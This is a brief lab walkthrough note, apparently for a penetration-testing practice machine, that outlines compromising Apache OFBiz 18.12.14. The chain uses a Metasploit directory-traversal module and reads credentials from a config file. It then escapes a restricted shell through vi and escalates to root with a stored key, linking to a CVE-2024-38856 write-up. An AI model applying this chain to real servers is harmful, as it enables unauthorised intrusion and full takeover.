# CLIENT02 — Apache OFBiz 18.12.14

```text
1. HTTPS :PORT Apache OFBiz 18.12.14
2. MSF apache_ofbiz_forgot_password_directory_traversal → shell as ofbiz (uid=999)
3. /opt/ofbiz/config/lab-ops.properties → <USER>:<PASSWORD>
4. SSH <USER>@HOST → rbash → vi → :set shell=/bin/sh → :shell
5. /etc/pam-keys/root.key → /bin/su root
6. /home/<USER>/local.txt + /root/proof.txt
```

Chi tiết khai thác: [CVE-2024-38856](../cves/ofbiz/CVE-2024-38856/README.md).
